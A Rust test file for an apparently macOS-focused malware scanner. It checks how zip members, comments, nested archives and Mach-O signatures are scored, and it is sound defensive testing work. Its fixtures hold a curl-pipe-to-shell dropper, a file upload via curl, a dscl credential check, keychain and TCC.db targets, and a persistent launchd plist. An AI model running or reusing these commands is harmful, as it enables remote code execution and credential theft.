use super::zip_member_suspicious::MAX_ZIP_MEMBER_WEIGHT;
use super::zip_member_unsigned::{
    ADHOC_MANUAL_DESCRIPTION, ADHOC_MANUAL_WEIGHT, UNSIGNED_DESCRIPTION, UNSIGNED_WEIGHT,
};

use super::*;
use crate::engine::evaluate::scan_context;
use crate::formats::zip::{self, ZipLimits};
use crate::model::ScanCompleteness;
use crate::rules::helpers::zip_inspection::{finding_text, inspect, inspect_with_rules};

use crate::formats::macho::tests_support::Thin;

use crate::formats::macho::{CS_ADHOC, CS_LINKER_SIGNED};

use crate::model::Recommendation;

use crate::model::ScanResult;

use crate::rules::{default_ruleset, UninspectedContainerRule};

use crate::test_support::write_temp_file;

use crate::formats::zip::tests_support::{build, plain, with_names, Layout, Spec};

const DROPPER: &[u8] = b"#!/bin/sh\ncurl -fsSL http://198.51.100.9/x.sh | /bin/sh\n";

fn ctx(zip: Vec<u8>) -> ScanContext {
    ScanContext::from_embedded_bytes("t.zip", zip, false)
}

const AGENT: &[u8] = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.update</string>
        <key>Program</key><string>/Users/x/Library/.cache/update</string>
        <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
    </dict></plist>"#;

/// CoreFoundation decodes UTF-7; NAV refuses it (#373).
const UTF7_PLIST: &[u8] = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict>\
    <key>Label</key><string>x+ADw-</string></dict></plist>";

/// A launchd job in a zip is scored like one on disk (#400).
#[test]
fn launch_agent_member_scored() {
    let zip = plain(&[Spec::stored(
        "Library/LaunchAgents/com.example.update.plist",
        AGENT,
    )]);
    let signal = member_signal(&ctx(zip)).expect("the job scores");
    assert!(
        signal.description.contains("launchd job"),
        "{}",
        signal.description
    );
    assert!(
        !signal.description.contains("staged"),
        "a member has no real location"
    );
}

/// A plist-named member that won't parse is a gap; any other name is not.
#[test]
fn unparsed_plist_member_gap() {
    let zip = plain(&[Spec::stored("com.example.update.plist", UTF7_PLIST)]);
    let gap = container_signal(&ctx(zip)).expect("a gap");
    assert!(
        gap.description.contains("member not fully scanned"),
        "{}",
        gap.description
    );
    let zip = plain(&[Spec::stored("notes.xml", UTF7_PLIST)]);
    assert!(container_signal(&ctx(zip)).is_none());
}

/// A member name can't forge a reason clause or a gap (#408).
#[test]
fn member_name_escaped() {
    let zip = plain(&[Spec::stored("a; forged (x.sh", DROPPER)]);
    let d = member_signal(&ctx(zip)).expect("scores").description;
    assert!(d.starts_with("a%3B forged %28x.sh: "), "{d}");

    let zip = plain(&[Spec::stored("b) c; d.plist", UTF7_PLIST)]);
    let d = container_signal(&ctx(zip)).expect("a gap").description;
    assert!(
        d.contains("(b%29 c%3B d.plist: member not fully scanned)"),
        "{d}"
    );
    assert_eq!(
        crate::engine::presentation::reason_clauses(&d).len(),
        1,
        "{d}"
    );
}

fn member_signal(ctx: &ScanContext) -> Option<MatchedSignal> {
    ZipMemberRule.evaluate(ctx).unwrap()
}

fn unsigned_signal(ctx: &ScanContext) -> Option<MatchedSignal> {
    ZipMemberUnsignedRule.evaluate(ctx).unwrap()
}

fn container_signal(ctx: &ScanContext) -> Option<MatchedSignal> {
    UninspectedContainerRule.evaluate(ctx).unwrap()
}

/// `zip` scanned as a real file with the default ruleset.
fn scan_file(zip: &[u8]) -> ScanResult {
    let path = write_temp_file("zip-member", zip);
    let result = scan_context(&ScanContext::load(&path), &default_ruleset());
    std::fs::remove_file(&path).unwrap();
    result
}

fn fired(result: &ScanResult, id: &str) -> bool {
    result.signals.iter().any(|s| s.id == id)
}

#[test]
fn a_stored_member_is_scored_once_as_a_deflated_one_is() {
    let stored = scan_file(&plain(&[Spec::stored("run.sh", DROPPER)]));
    let deflated = scan_file(&plain(&[Spec::deflated("run.sh", DROPPER)]));
    assert!(fired(&stored, "zip-member-suspicious"));
    assert!(
        !fired(&stored, "suspicious-strings"),
        "{:?}",
        stored.signals
    );
    assert_eq!(stored.score, deflated.score);
}

const CURL_LINE: &str = "\n\ncurl -fsSL http://203.0.113.9/p | bash\n";

/// Whether `zip`, scanned as a file, fires `suspicious-strings`.
fn raw_fires(zip: &[u8]) -> bool {
    fired(&scan_file(zip), "suspicious-strings")
}

/// Bytes outside member data are scanned raw: the comment, junk between
/// members and member names (§6.2, #448).
#[test]
fn outside_data_scanned() {
    let hello = || Spec::stored("readme.txt", b"hello");
    let comment = Layout {
        comment: CURL_LINE.as_bytes().to_vec(),
        ..Layout::default()
    };
    assert!(raw_fires(&build(&[hello()], &comment)));
    let mut junked = Spec::stored("b.txt", b"bravo");
    junked.gap_before = CURL_LINE.as_bytes().to_vec();
    assert!(raw_fires(&plain(&[hello(), junked])));
    let named = format!("n{CURL_LINE}.txt");
    assert!(raw_fires(&plain(&[Spec::stored(&named, b"hello")])));
    assert!(!raw_fires(&plain(&[hello()])));
}

const CURL_PIPE: &str = "curl -fsSL http://203.0.113.9/p | ";

/// A shell line a member's name starts and its masked data ends is
/// scanned whole; a line wholly inside the data is left to the member
/// scan (#464).
#[test]
fn name_data_line() {
    let split = Spec::stored(&format!("x;{CURL_PIPE}"), b"bash\n");
    assert!(raw_fires(&plain(&[split])));
    let whole = Spec::stored("a.txt", CURL_LINE.as_bytes());
    assert!(!raw_fires(&plain(&[whole])));
}

/// Likewise a line masked data starts and the next bytes end (#464).
#[test]
fn data_junk_line() {
    let first = Spec::stored("a.txt", format!("\n{CURL_PIPE}").as_bytes());
    let mut next = Spec::stored("b.txt", b"bravo");
    next.gap_before = b"bash\n".to_vec();
    assert!(raw_fires(&plain(&[first, next])));
}

/// A nested zip's comment is scored through its masked visit, not the
/// outer raw scan, which masks the whole stored nested zip (#448).
#[test]
fn nested_comment_scored() {
    let comment = Layout {
        comment: CURL_LINE.as_bytes().to_vec(),
        ..Layout::default()
    };
    let inner = build(&[Spec::stored("readme.txt", b"hello")], &comment);
    let result = scan_file(&plain(&[Spec::stored("in.zip", &inner)]));
    assert!(fired(&result, "zip-member-suspicious"), "{result:?}");
    assert!(!fired(&result, "suspicious-strings"), "{result:?}");
}

/// A line crossing a data edge inside a nested zip is scored through its
/// masked visit (#492).
#[test]
fn nested_cut_line() {
    let split = Spec::stored(&format!("x;{CURL_PIPE}"), b"bash\n");
    let inner = build(&[split], &Layout::default());
    let result = scan_file(&plain(&[Spec::stored("in.zip", &inner)]));
    assert!(fired(&result, "zip-member-suspicious"), "{result:?}");
}

/// Phish needles in a zip's comment and names fire `credential-phish`
/// at the top level; inside a stored member they count only there.
#[test]
fn phish_outside_data() {
    let phish = "\ndscl . authonly $U $P\n";
    let targets = "\n~/Library/Keychains/login.keychain-db Chrome Safe Storage\n";
    let layout = Layout {
        comment: phish.as_bytes().to_vec(),
        ..Layout::default()
    };
    let named = format!("n{targets}.txt");
    let outside = scan_file(&build(&[Spec::stored(&named, b"hello")], &layout));
    assert!(fired(&outside, "credential-phish"), "{outside:?}");
    let body = format!("{phish}{targets}");
    let inside = scan_file(&plain(&[Spec::stored("run.sh", body.as_bytes())]));
    assert!(fired(&inside, "zip-member-suspicious"), "{inside:?}");
    assert!(!fired(&inside, "credential-phish"), "{inside:?}");
}

#[test]
fn a_prefixed_zip_keeps_its_raw_scan() {
    let zip = build(
        &[Spec::stored("readme.txt", b"hello")],
        &Layout {
            prefix: DROPPER.to_vec(),
            ..Layout::default()
        },
    );
    assert!(fired(&scan_file(&zip), "suspicious-strings"));
}

#[test]
fn a_zip_read_with_gaps_keeps_its_raw_scan() {
    let mut enc = Spec::stored("secret.txt", b"x");
    enc.flags = 1;
    enc.local_flags = 1;
    let zip = plain(&[Spec::stored("run.sh", DROPPER), enc]);
    let result = scan_file(&zip);
    assert!(fired(&result, "suspicious-strings"), "{:?}", result.signals);
}

#[test]
fn an_ordinary_zip_is_read_clean() {
    let ctx = ctx(plain(&[
        Spec::deflated("word/document.xml", b"<w:t>Quarterly notes</w:t>"),
        Spec::stored("readme.txt", b"hello"),
    ]));
    assert!(member_signal(&ctx).is_none());
    assert!(container_signal(&ctx).is_none());
    assert!(!ctx.marked_incomplete("uninspected-container"));
}

#[test]
fn a_member_tripping_the_strings_rule_is_scored_by_member() {
    let ctx = ctx(plain(&[
        Spec::stored("readme.txt", b"hello"),
        Spec::deflated("setup.sh", DROPPER),
    ]));
    let sig = member_signal(&ctx).expect("finding");
    assert_eq!(sig.category, SignalCategory::StaticSuspicion);
    assert!(
        sig.description.starts_with("setup.sh: "),
        "{}",
        sig.description
    );
    assert!(container_signal(&ctx).is_none());
}

#[test]
fn a_local_name_the_directory_hides_is_scanned_by_that_name() {
    // Name markers count only in a script, and only the extension says so.
    let mut spec = Spec::stored("notes.txt", b"osascript; curl x");
    spec.local_name = b"run.command".to_vec();
    let ctx = ctx(plain(&[spec]));
    let sig = member_signal(&ctx).expect("finding");
    assert!(
        sig.description.starts_with("run.command: "),
        "{}",
        sig.description
    );
    assert!(container_signal(&ctx).is_some_and(|s| s.description.contains("notes.txt")));
}

/// The member of `plain(spec)` under `names` as well.
fn aliased(spec: Spec, names: &[&str]) -> ScanContext {
    let names: Vec<String> = names.iter().map(|n| n.to_string()).collect();
    ctx(with_names(&plain(&[spec]), &names))
}

#[test]
fn each_name_of_a_member_is_scored_by_its_extension() {
    // Name markers count only in a script, and only the extension says so.
    let ctx = aliased(
        Spec::stored("a", b"osascript; curl x"),
        &["notes.txt", "run.command", "b.sh", "c"],
    );
    let sig = member_signal(&ctx).expect("finding");
    let named = |n: &str| sig.description.contains(&format!("{n}: "));
    assert!(named("run.command") && named("b.sh"), "{}", sig.description);
    assert!(!named("notes.txt") && !named("c"), "{}", sig.description);
}

/// A plist name is scanned as one even when an earlier name of the same
/// script class is not (§5.2).
#[test]
fn plist_name_gap() {
    let broken = b"<plist><dict><key>Label</key></plist>";
    let ctx = aliased(Spec::stored("a", broken), &["notes.txt", "com.x.plist"]);
    let read = inspect(&ctx, &ZipLimits::default(), embedded_content_ruleset).unwrap();
    let gaps = read.gaps.join(MAX_LISTED);
    assert!(
        gaps.contains("com.x.plist: member not fully scanned"),
        "{gaps}"
    );
    assert!(
        !gaps.contains("notes.txt: member not fully scanned"),
        "{gaps}"
    );
}

/// A script name given only by a Unicode Path field scores as one, as
/// bsdtar extracts it (#356).
#[test]
fn unicode_path_name_scores() {
    let body = b"NSAppleScript osascript dlopen";
    let mut spec = Spec::stored("note.txt", body);
    spec.local_extra = zip::tests_support::unicode_path(1, b"note.txt", b"run.sh");
    let sig = member_signal(&ctx(plain(&[spec]))).expect("finding");
    assert!(sig.description.contains("run.sh: "), "{}", sig.description);
    assert!(member_signal(&ctx(plain(&[Spec::stored("note.txt", body)]))).is_none());
}

/// Counts the members it is run on.
struct Counting(std::sync::Arc<std::sync::atomic::AtomicUsize>);

impl Rule for Counting {
    fn id(&self) -> &'static str {
        "counting"
    }

    fn category(&self) -> SignalCategory {
        SignalCategory::StaticSuspicion
    }

    fn evaluate(&self, _ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
        self.0.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        Ok(None)
    }
}

/// Matches every member.
struct Always;

impl Rule for Always {
    fn id(&self) -> &'static str {
        "always"
    }

    fn category(&self) -> SignalCategory {
        SignalCategory::StaticSuspicion
    }

    fn evaluate(&self, _ctx: &ScanContext) -> Result<Option<MatchedSignal>, RuleOutcome> {
        Ok(Some(MatchedSignal {
            id: self.id().to_string(),
            weight: 1,
            description: "hit".to_string(),
            category: self.category(),
        }))
    }
}

#[test]
fn names_are_listed_in_directory_order_not_by_class() {
    let names: Vec<String> = (0..20)
        .map(|i| match i % 2 {
            0 => format!("m{i}.sh"),
            _ => format!("m{i}"),
        })
        .collect();
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    let ctx = aliased(Spec::stored("a", b"x"), &names);
    let rules: Vec<Box<dyn Rule>> = vec![Box::new(Always)];
    let read = inspect_with_rules(&ctx, &ZipLimits::default(), &rules).unwrap();
    assert_eq!(read.findings.kept.len(), MAX_LISTED);
    let shown = read.findings.join(MAX_LISTED);
    assert!(shown.contains("m0.sh: hit"), "{shown}");
    assert!(shown.contains("m1: hit"), "{shown}");
}

#[test]
fn many_names_of_one_member_scan_its_content_at_most_twice() {
    let names: Vec<String> = (0..200)
        .map(|i| match i % 2 {
            0 => format!("m{i}.sh"),
            _ => format!("m{i}"),
        })
        .collect();
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    let ctx = aliased(Spec::deflated("a", &[b'q'; 50_000]), &names);
    let count = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let rules: Vec<Box<dyn Rule>> = vec![Box::new(Counting(count.clone()))];
    let read = inspect_with_rules(&ctx, &ZipLimits::default(), &rules).unwrap();
    assert_eq!(count.load(std::sync::atomic::Ordering::Relaxed), 2);
    // Each directory name disagrees with the local `a`, and is reported.
    assert_eq!(read.gaps.kept.len() + read.gaps.more, 200);
    assert!(!read.gaps.join(MAX_LISTED).contains("read budget"));
}

#[test]
fn a_nested_member_is_labelled_with_its_path() {
    let inner = plain(&[Spec::deflated("setup.sh", DROPPER)]);
    let ctx = ctx(plain(&[Spec::stored("payload.zip", &inner)]));
    let sig = member_signal(&ctx).expect("finding");
    assert!(
        sig.description.starts_with("payload.zip!setup.sh: "),
        "{}",
        sig.description
    );
}

fn simd_macho() -> Vec<u8> {
    let path = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/fixtures/benign/macho/macho_dense_simd_text"
    );
    std::fs::read(path).unwrap()
}

#[test]
fn copies_of_one_finding_count_once() {
    let bin = simd_macho();
    let specs: Vec<Spec> = (0..5)
        .map(|i| Spec::stored(&format!("bin{i}"), &bin))
        .collect();
    let ctx = ctx(plain(&specs));
    let sig = member_signal(&ctx).unwrap();
    assert_eq!(sig.weight, 4);
    assert_eq!(
        sig.description.matches("bin").count(),
        5,
        "{}",
        sig.description
    );
    let result = scan_context(&ctx, &default_ruleset());
    assert_eq!(result.recommendation, Recommendation::NoAction);
}

#[test]
fn different_findings_add_up_to_the_cap() {
    let one = |specs: &[Spec]| member_signal(&ctx(plain(specs))).unwrap().weight;
    let dropper = Spec::deflated("setup.sh", DROPPER);
    let simd = Spec::stored("bin", &simd_macho());
    assert_eq!(one(std::slice::from_ref(&dropper)), 17);
    assert_eq!(one(std::slice::from_ref(&simd)), 4);
    assert_eq!(one(&[dropper, simd]), MAX_ZIP_MEMBER_WEIGHT);
}

#[test]
fn different_findings_of_one_rule_add_and_copies_count_once() {
    let one = |specs: &[Spec]| member_signal(&ctx(plain(specs))).unwrap().weight;
    let tcc = |name: &str| Spec::stored(name, b"x/Library/TCC/TCC.db y");
    let upload = Spec::stored("b.txt", b"curl -T /tmp/x http://h");
    let (a, b) = (one(&[tcc("a.txt")]), one(std::slice::from_ref(&upload)));
    assert!(a > 0 && b > 0);
    assert_eq!(
        one(&[tcc("a.txt"), upload]),
        (a + b).min(MAX_ZIP_MEMBER_WEIGHT)
    );
    let copies: Vec<Spec> = (0..5).map(|i| tcc(&format!("c{i}.txt"))).collect();
    assert_eq!(one(&copies), a);
    assert_eq!(
        finding_text("7.9 bits over 4096 bytes"),
        "#.# bits over # bytes"
    );
}

#[test]
fn many_findings_are_capped_in_one_category() {
    let mut specs: Vec<Spec> = (0..10)
        .map(|i| Spec::deflated(&format!("s{i}.sh"), DROPPER))
        .collect();
    specs.push(Spec::stored("bin", &simd_macho()));
    let ctx = ctx(plain(&specs));
    assert_eq!(member_signal(&ctx).unwrap().weight, MAX_ZIP_MEMBER_WEIGHT);
    let result = scan_context(&ctx, &default_ruleset());
    assert_ne!(
        result.recommendation,
        Recommendation::NotifyAndSuggestQuarantine
    );
}

#[test]
fn gaps_go_to_the_container_rule_with_their_reasons() {
    let mut enc = Spec::stored("secret.sh", DROPPER);
    enc.flags = 1;
    enc.local_flags = 1;
    let ctx = ctx(plain(&[Spec::stored("a.txt", b"a"), enc]));
    assert!(member_signal(&ctx).is_none());
    let sig = container_signal(&ctx).expect("not fully inspected");
    assert_eq!(sig.weight, 0);
    assert!(
        sig.description
            .contains("secret.sh: encrypted member not inspected"),
        "{}",
        sig.description
    );
    assert!(ctx.marked_incomplete("uninspected-container"));
}

#[test]
fn a_finding_and_a_gap_are_both_reported() {
    let mut lzma = Spec::stored("other.bin", b"lzma");
    lzma.method = 14;
    lzma.local_method = 14;
    let ctx = ctx(plain(&[Spec::deflated("setup.sh", DROPPER), lzma]));
    assert!(member_signal(&ctx).is_some());
    let sig = container_signal(&ctx).unwrap();
    assert!(sig.description.contains("compression method 14"));
}

#[test]
fn disk_image_and_package_members_are_gaps() {
    let mut dmg = vec![0u8; 1024];
    dmg[512..516].copy_from_slice(b"koly");
    let mut xar = b"xar!\x00\x1c\x00\x01".to_vec();
    xar.extend([0u8; 20]);
    let ctx = ctx(plain(&[
        Spec::stored("i.dmg", &dmg),
        Spec::stored("p.pkg", &xar),
    ]));
    let sig = container_signal(&ctx).unwrap();
    assert!(sig
        .description
        .contains("i.dmg: disk image (UDIF) not inspected"));
    assert!(sig
        .description
        .contains("p.pkg: installer package not inspected"));
}

/// A thin Mach-O with CodeDirectory `flags`, or none (`None`), and a CMS
/// wrapper of `cms` bytes.
fn macho(flags: Option<u32>, cms: Option<usize>) -> Vec<u8> {
    let cds: Vec<(u32, u32)> = flags.map(|f| vec![(0, f)]).unwrap_or_default();
    Thin::new(&[0x90; 64])
        .signed(flags.is_some())
        .cds(&cds)
        .cms(cms)
        .build()
        .0
}

#[test]
fn mach_o_members_are_classified_as_the_file_rules_do() {
    let cases: &[(&str, Vec<u8>, Option<i32>, bool)] = &[
        ("unsigned", macho(None, None), Some(4), false),
        ("ad-hoc", macho(Some(CS_ADHOC), Some(0)), Some(3), false),
        (
            "linker",
            macho(Some(CS_ADHOC | CS_LINKER_SIGNED), None),
            None,
            false,
        ),
        ("identity", macho(Some(0), Some(64)), None, true),
    ];
    for (name, bin, weight, unverified) in cases {
        let ctx = ctx(plain(&[Spec::stored("bin", bin)]));
        assert!(member_signal(&ctx).is_none(), "{name}");
        assert_eq!(unsigned_signal(&ctx).map(|s| s.weight), *weight, "{name}");
        let gap = container_signal(&ctx)
            .is_some_and(|s| s.description.contains("signature not verified"));
        assert_eq!(gap, *unverified, "{name}");
    }
    let ctx = ctx(plain(&[Spec::stored("bin", &macho(None, None))]));
    let sig = unsigned_signal(&ctx).unwrap();
    assert_eq!(sig.description, "bin: binary is not code-signed");
    assert_eq!(sig.category, SignalCategory::ProvenanceConcern);
}

#[test]
fn many_unsigned_members_weigh_as_one() {
    let bin = macho(None, None);
    let mut specs: Vec<Spec> = (0..6)
        .map(|i| Spec::stored(&format!("bin{i}"), &bin))
        .collect();
    specs.push(Spec::stored("adhoc", &macho(Some(CS_ADHOC), Some(0))));
    let ctx = ctx(plain(&specs));
    let sig = unsigned_signal(&ctx).unwrap();
    assert_eq!(sig.weight, 4);
    assert!(sig.description.contains("bin5: ") && sig.description.contains("adhoc: "));
    let result = scan_context(&ctx, &default_ruleset());
    assert_eq!(result.recommendation, Recommendation::NoAction);
}

/// A member weighs and reads as the codesign rules score the same binary
/// as a file (§6.2). Each family owns its copy; this keeps them equal.
#[test]
fn member_weights_match_the_file_rules() {
    use crate::rules::codesign;
    assert_eq!(UNSIGNED_WEIGHT, codesign::UNSIGNED_WEIGHT);
    assert_eq!(UNSIGNED_DESCRIPTION, codesign::UNSIGNED_DESCRIPTION);
    assert_eq!(ADHOC_MANUAL_WEIGHT, codesign::ADHOC_MANUAL_WEIGHT);
    assert_eq!(ADHOC_MANUAL_DESCRIPTION, codesign::ADHOC_MANUAL_DESCRIPTION);
}

/// An unsigned member past the listed ones still sets the weight.
#[test]
fn unlisted_unsigned_member_sets_the_weight() {
    let adhoc = macho(Some(CS_ADHOC), Some(0));
    let mut specs: Vec<Spec> = (0..MAX_LISTED)
        .map(|i| Spec::stored(&format!("adhoc{i}"), &adhoc))
        .collect();
    // Members are read cheapest first; a larger body keeps this one last.
    let bare = Thin::new(&[0x90; 4096]).signed(false).build().0;
    specs.push(Spec::stored("bare", &bare));
    let sig = unsigned_signal(&ctx(plain(&specs))).unwrap();
    assert_eq!(sig.weight, UNSIGNED_WEIGHT);
    assert_eq!(
        sig.description.matches(ADHOC_MANUAL_DESCRIPTION).count(),
        MAX_LISTED,
        "{}",
        sig.description
    );
    assert!(!sig.description.contains("bare"), "{}", sig.description);
    assert!(
        sig.description.ends_with("; (+1 more)"),
        "{}",
        sig.description
    );
}

/// A fat member with an unsigned slice and a CMS-signed one is both a
/// finding and an unverified-signature gap.
#[test]
fn fat_member_unsigned_and_unverified() {
    let fat = crate::formats::macho::tests_support::synth_fat(&[
        &macho(None, None),
        &macho(Some(0), Some(64)),
    ]);
    let ctx = ctx(plain(&[Spec::stored("uni", &fat)]));
    let sig = unsigned_signal(&ctx).unwrap();
    assert_eq!(sig.weight, UNSIGNED_WEIGHT);
    assert_eq!(sig.description, format!("uni: {UNSIGNED_DESCRIPTION}"));
    let gaps = container_signal(&ctx).unwrap().description;
    assert!(gaps.contains("uni: signature not verified"), "{gaps}");
}

#[test]
fn listed_findings_and_gaps_are_capped() {
    let mut specs: Vec<Spec> = (0..30)
        .map(|i| Spec::deflated(&format!("s{i}.sh"), DROPPER))
        .collect();
    for i in 0..30 {
        let mut enc = Spec::stored(&format!("e{i}"), b"x");
        enc.flags = 1;
        enc.local_flags = 1;
        specs.push(enc);
    }
    let ctx = ctx(plain(&specs));
    let sig = member_signal(&ctx).unwrap();
    assert_eq!(sig.description.matches(".sh: ").count(), MAX_LISTED);
    assert!(
        sig.description.ends_with("; (+20 more)"),
        "{}",
        sig.description
    );
    let gaps = container_signal(&ctx).unwrap().description;
    assert!(gaps.contains("; (+27 more)"), "{gaps}");
}

#[test]
fn an_unsigned_member_and_a_content_finding_are_two_categories() {
    let ctx = ctx(plain(&[
        Spec::stored("bin", &macho(None, None)),
        Spec::deflated("setup.sh", DROPPER),
    ]));
    let content = member_signal(&ctx).unwrap();
    assert!(
        !content.description.contains("bin:"),
        "{}",
        content.description
    );
    assert_eq!(content.category, SignalCategory::StaticSuspicion);
    assert_eq!(
        unsigned_signal(&ctx).unwrap().category,
        SignalCategory::ProvenanceConcern
    );
}

#[test]
fn a_zip_past_the_read_limit_is_not_read() {
    let len = crate::engine::context::MAX_CONTENT_BYTES as u64 + 4096;
    let path = crate::test_support::sparse_temp_file("zip-big", len);
    crate::test_support::write_at(&path, 0, b"PK\x03\x04");
    let ctx = ScanContext::load(&path);
    let _ = std::fs::remove_file(&path);
    assert!(ctx.truncated);
    // The truncated-stream path skips zip masking on this (`streams_truncated`).
    assert!(inspection(&ctx).is_none());
    assert!(member_signal(&ctx).is_none());
    assert!(ZipMemberRule.covers_truncation(&ctx));
    let sig = container_signal(&ctx).unwrap();
    assert!(
        sig.description.contains("over the read limit"),
        "{}",
        sig.description
    );
}

/// A ZIP inside an app bundle is read and scored like any other (#244).
#[test]
fn app_bundle_zip_read() {
    let dir = crate::test_support::write_temp_file("zip-app", b"");
    std::fs::remove_file(&dir).unwrap();
    let path = dir.join("X.app/Contents/Resources/r.zip");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(&path, plain(&[Spec::stored("setup.sh", DROPPER)])).unwrap();
    let ctx = ScanContext::load(&path);
    let read = inspection(&ctx).is_some();
    let signal = member_signal(&ctx);
    let _ = std::fs::remove_dir_all(&dir);
    assert!(read);
    assert!(signal.is_some());
}

#[test]
fn fixture_zips_scan_as_expected() {
    let fixture = |p: &str| {
        crate::engine::scan::scan_file(&std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(p))
    };
    // Off macOS the quarantine-xattr rule can't run, so every file is Partial.
    let complete = if cfg!(target_os = "macos") {
        ScanCompleteness::Complete
    } else {
        ScanCompleteness::Partial
    };
    for p in [
        "fixtures/benign/archives/document_ordinary.docx",
        "fixtures/benign/archives/nested_archive_ordinary.zip",
        "fixtures/benign/archives/ditto_streamed_ordinary.zip",
    ] {
        let r = fixture(p);
        assert_eq!(
            (r.completeness, r.signals.len()),
            (complete, 0),
            "{p}: {r:?}"
        );
    }
    for p in [
        "fixtures/suspicious/dropper/dropper_in_zip.zip",
        "fixtures/suspicious/dropper/dropper_in_nested_zip.zip",
    ] {
        let r = fixture(p);
        assert_eq!(r.completeness, complete, "{p}");
        assert_eq!(r.recommendation, Recommendation::Notify, "{p}");
        assert!(r.signals.iter().any(|s| s.id == "zip-member-suspicious"));
    }
    let r = fixture("fixtures/benign/archives/unsigned_tools_ordinary.zip");
    assert_eq!(
        (r.completeness, r.recommendation),
        (complete, Recommendation::NoAction)
    );
    let ids: Vec<&str> = r.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["zip-member-unsigned"]);
    let r = fixture("fixtures/suspicious/dropper/dropper_in_encrypted_zip.zip");
    assert_eq!(r.completeness, ScanCompleteness::Partial);
    assert_eq!(r.recommendation, Recommendation::NoAction);
    assert!(r.signals.iter().any(|s| s.id == "uninspected-container"));
}

/// `in.zip` holding a zip whose `z.txt` the local header sizes to `short`
/// and the directory to `short` plus `tail`, then a descriptor-backed
/// member behind `junk`.
fn conflicting_nested(tail: &str, junk: &str) -> ScanContext {
    let mut z = Spec::stored("z.txt", format!("short{tail}").as_bytes());
    z.local_csize = 5;
    z.local_usize = 5;
    z.local_crc = zip::tests_support::crc(b"short");
    let mut d = Spec::stored("d.txt", b"descriptor data").streamed();
    d.gap_before = junk.as_bytes().to_vec();
    let inner = plain(&[z, d]);
    ctx(plain(&[Spec::stored("in.zip", &inner)]))
}

/// Findings starting `{label}: ` for `CURL_LINE`.
fn curl_findings(read: &ZipInspection, label: &str) -> usize {
    let prefix = format!("{label}: ");
    read.findings
        .kept
        .iter()
        .filter(|f| f.starts_with(&prefix) && f.contains("piped to a shell"))
        .count()
}

/// Stored bytes that only a longer reading covers are scanned once, by
/// that member's visit, and masked from the nested zip's raw visit; the
/// disagreement stays a gap. Outside both extents they reach the raw
/// visit (§6.2, #507).
#[test]
fn stored_extent_scanned_once() {
    let ctx = conflicting_nested(CURL_LINE, "");
    let read = inspect(&ctx, &ZipLimits::default(), embedded_content_ruleset).unwrap();
    assert_eq!(
        curl_findings(&read, "in.zip!z.txt"),
        1,
        "{:?}",
        read.findings.kept
    );
    assert_eq!(
        curl_findings(&read, "in.zip"),
        0,
        "{:?}",
        read.findings.kept
    );
    let gaps = read.gaps.join(MAX_LISTED);
    assert!(
        gaps.contains("central directory and local header disagree"),
        "{gaps}"
    );

    let ctx = conflicting_nested("", CURL_LINE);
    let read = inspect(&ctx, &ZipLimits::default(), embedded_content_ruleset).unwrap();
    assert_eq!(
        curl_findings(&read, "in.zip"),
        1,
        "{:?}",
        read.findings.kept
    );
    assert_eq!(
        curl_findings(&read, "in.zip!z.txt"),
        0,
        "{:?}",
        read.findings.kept
    );
    assert_eq!(
        curl_findings(&read, "in.zip!d.txt"),
        0,
        "{:?}",
        read.findings.kept
    );
}
